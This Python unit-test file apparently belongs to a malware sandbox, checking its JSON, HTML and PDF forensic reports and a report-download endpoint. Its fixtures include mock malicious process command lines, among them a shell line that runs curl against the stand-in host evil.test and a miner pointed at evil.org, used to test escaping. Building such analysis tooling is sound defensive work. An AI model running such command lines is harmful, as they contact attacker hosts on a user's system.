"""Unit Tests for MalVim Forensic Report Generator."""

import json
import tempfile
from pathlib import Path

import pytest
from app.analysis.reporter import generate_forensic_report, generate_html_report
from app.analysis.static_pipeline import StaticAnalysisResult
from app.telemetry.models import ActorInfo, GuestEvent, NetworkSinkEntry


def test_generate_json_and_html_reports():
    """Verify JSON and standalone HTML reports are correctly structured and persisted."""
    events = [
        GuestEvent(
            session_id="sess_rep_test",
            relative_sec=1.2,
            category="process",
            action="execve",
            actor=ActorInfo(pid=100, exe="/tmp/miner", cmdline="./miner --pool evil.org"),
            severity="malicious",
            tags=["T1059.004"],
        )
    ]
    sinks = [
        NetworkSinkEntry(
            id="sink_1",
            timestamp="2026-11-02T12:00:00Z",
            relative_sec=1.5,
            type="dns",
            request="A evil.org",
            response="192.168.100.2",
            pid=100,
            bytes=48,
            status="sinked",
        )
    ]
    static_res = StaticAnalysisResult(
        name="miner",
        size_bytes=4096,
        hashes={"md5": "111", "sha1": "222", "sha256": "333"},
        mime_type="application/x-executable",
        architecture="ELF 64-bit",
        initial_risk="suspicious",
    )

    with tempfile.TemporaryDirectory() as tmpdir:
        out_dir = Path(tmpdir)
        report_data, html_content = generate_forensic_report(
            session_id="sess_rep_test",
            events=events,
            network_sinks=sinks,
            static_result=static_res,
            duration_sec=90,
            output_dir=out_dir,
        )

        # 1. Verify JSON report data structure
        assert report_data["session_id"] == "sess_rep_test"
        assert report_data["duration_sec"] == 90
        assert "verdict" in report_data
        assert len(report_data["process_tree"]) == 1
        assert len(report_data["network_sinks"]) == 1
        assert report_data["sample"]["hashes"]["sha256"] == "333"

        # Verify files on disk
        json_file = out_dir / "report.json"
        html_file = out_dir / "report.html"
        assert json_file.exists()
        assert html_file.exists()

        # Check JSON file content parses
        parsed_json = json.loads(json_file.read_text(encoding="utf-8"))
        assert parsed_json["session_id"] == "sess_rep_test"

        # 2. Verify HTML report contents
        assert "<!DOCTYPE html>" in html_content
        assert "MalVim Analysis Report" in html_content
        assert "sess_rep_test" in html_content
        assert "Target Sample Metadata" in html_content
        assert "MITRE ATT&CK Matrix Findings" in html_content
        assert "Process Causality Tree (DAG)" in html_content
        assert "Network Interceptions & Sinks" in html_content
        assert "evil.org" in html_content
        assert "var(--bg-primary)" in html_content  # Verifies zero-CDN dark tokens


def test_generate_pdf_report_and_fallback():
    """Verify clean-room server-side executive PDF generation, nested process trees, XML escaping, and ReportLab fallback."""
    from app.reporting.pdf_generator import (
        generate_pdf_report,
        _flatten_process_tree,
        _generate_reportlab_pdf,
        _render_dossier_html,
    )

    events = [
        GuestEvent(
            session_id="sess_pdf_unit",
            relative_sec=0.5,
            category="process",
            action="execve",
            actor=ActorInfo(pid=101, ppid=1, exe="/bin/dropper.sh", cmdline="/bin/sh /tmp/dropper.sh"),
            severity="malicious",
            tags=["T1059.004", "malware"],
        ),
        GuestEvent(
            session_id="sess_pdf_unit",
            relative_sec=2.75,
            category="process",
            action="execve",
            actor=ActorInfo(
                pid=102,
                ppid=101,
                exe="/tmp/worker.sh",
                cmdline="/bin/sh -c 'echo <payload> & curl http://evil.test/?a=1&b=2'",
            ),
            severity="malicious",
            tags=["T1059.004"],
        ),
    ]
    sinks = [
        NetworkSinkEntry(
            id="sink_pdf_1",
            timestamp="2026-11-09T14:00:01Z",
            relative_sec=3.1,
            type="dns",
            request="A evil.test",
            response="192.168.100.2",
            pid=102,
            bytes=64,
            status="sinked",
        )
    ]
    static_res = StaticAnalysisResult(
        name="trojan_stealer.exe",
        size_bytes=10240,
        hashes={
            "sha256": "abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567890",
            "md5": "0123456789abcdef0123456789abcdef",
            "sha1": "0123456789abcdef0123456789abcdef01234567",
        },
        mime_type="application/x-dosexec",
        architecture="PE32+ x86_64",
        initial_risk="malicious",
    )

    sample_report, _ = generate_forensic_report(
        session_id="sess_pdf_unit",
        events=events,
        network_sinks=sinks,
        static_result=static_res,
        duration_sec=45,
        dropped_artifacts=[
            {
                "path": "C:\\Windows\\Temp\\payload.bin",
                "sha256": "1122334455667788990011223344556677889900112233445566778899001122",
                "size_bytes": 510,
                "threat_verdict": "malicious",
            }
        ],
    )

    # Confirm nested children exist in ProcessNodeData.to_dict() output and flatten preserves both
    flat = _flatten_process_tree(sample_report["process_tree"])
    assert len(flat) == 2
    assert flat[1]["_depth"] == 1
    assert flat[1]["startTimeSec"] == 2.75

    # Verify HTML rendering preserves child process, startTimeSec, risk, File Size header, and XML/HTML escaping
    rendered_html = _render_dossier_html(sample_report)
    assert "+2.75s" in rendered_html
    assert "&lt;payload&gt; &amp; curl" in rendered_html
    assert "min-width:90px; white-space:nowrap;" in rendered_html
    assert "OutPost" not in rendered_html

    with tempfile.TemporaryDirectory() as tmpdir:
        out_pdf = Path(tmpdir) / "report.pdf"

        # 1. Primary PDF generation (Chromium or fallback)
        pdf_bytes = generate_pdf_report(sample_report, output_path=out_pdf, force_regenerate=True)
        assert out_pdf.exists()
        assert out_pdf.stat().st_size > 0
        assert pdf_bytes.startswith(b"%PDF-")

        # 2. Verify caching returns identical bytes
        cached_bytes = generate_pdf_report(sample_report, output_path=out_pdf, force_regenerate=False)
        assert cached_bytes == pdf_bytes

        # 3. Explicit pure-python ReportLab fallback (with < & characters and dropped files)
        rl_pdf = Path(tmpdir) / "reportlab.pdf"
        rl_bytes = _generate_reportlab_pdf(sample_report, output_path=rl_pdf)
        assert rl_pdf.exists()
        assert rl_pdf.stat().st_size > 0
        assert rl_bytes.startswith(b"%PDF-")

        # 4. Nested report_data["session"] shape and empty score_breakdown on MALICIOUS session
        malicious_no_breakdown = {
            "session": {
                "session_id": "sess_nested_100",
                "created_at_iso": "2026-11-09T14:00:00Z",
                "duration_sec": 30,
                "os_profile": "linux_alpine",
                "sample_name": "miner<v2>&1.sh",
                "sample_sha256": "deadbeef" * 8,
                "verdict": {
                    "verdict": "MALICIOUS",
                    "score": 100,
                    "confidence": 1.0,
                    "detectedSignatures": ["XMRig Stratum Mining"],
                    "score_breakdown": [],
                },
                "process_tree": sample_report["process_tree"],
            }
        }
        nested_html = _render_dossier_html(malicious_no_breakdown)
        assert "Baseline clean session" not in nested_html
        assert "XMRig Stratum Mining" in nested_html
        rl_nested = _generate_reportlab_pdf(malicious_no_breakdown)
        assert rl_nested.startswith(b"%PDF-")


def test_api_download_session_report_pdf():
    """Verify GET /api/v1/sessions/{session_id}/report.pdf returns FileResponse attachment."""
    from fastapi.testclient import TestClient
    from app.main import app
    from app.api.sessions import get_manager

    manager = get_manager()
    session_id = "sess_pdf_api_test"
    session_dir = manager.sessions_dir / session_id
    session_dir.mkdir(parents=True, exist_ok=True)

    report_file = session_dir / "report.json"
    report_data = {
        "session_id": session_id,
        "generated_at": "2026-11-09T14:30:00Z",
        "duration_sec": 60,
        "sample": {
            "name": "miner.sh",
            "size_bytes": 512,
            "hashes": {
                "sha256": "fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210",
            },
        },
        "verdict": {
            "verdict": "MALICIOUS",
            "score": 90,
            "mitreTechniques": [{"id": "T1496", "name": "Resource Hijacking", "tactic": "Impact", "count": 1}],
            "score_breakdown": [
                {"rule": "XMRig Miner", "technique_id": "T1496", "points": 90, "category": "execution", "reason": "Miner loop"}
            ],
        },
        "process_tree": [
            {"pid": 200, "ppid": 1, "name": "miner.sh", "cmdline": "/bin/sh miner.sh", "spawn_time": 0.2, "severity": "malicious"}
        ],
        "network_sinks": [
            {"type": "dns", "request": "pool.supportxmr.com", "response": "192.168.100.2", "relative_sec": 0.5, "bytes": 64, "status": "sinked"}
        ],
    }
    report_file.write_text(json.dumps(report_data), encoding="utf-8")

    try:
        client = TestClient(app)
        response = client.get(f"/api/v1/sessions/{session_id}/report.pdf")
        assert response.status_code == 200
        assert response.headers["content-type"] == "application/pdf"
        assert f"OpenWare_Dossier_{session_id}.pdf" in response.headers["content-disposition"]
        assert response.content.startswith(b"%PDF-")
        assert len(response.content) > 1000

        # Verify cached report.pdf was created in session directory
        cached_pdf = session_dir / "report.pdf"
        assert cached_pdf.exists()
        assert cached_pdf.stat().st_size > 0
    finally:
        import shutil
        if session_dir.exists():
            shutil.rmtree(session_dir, ignore_errors=True)

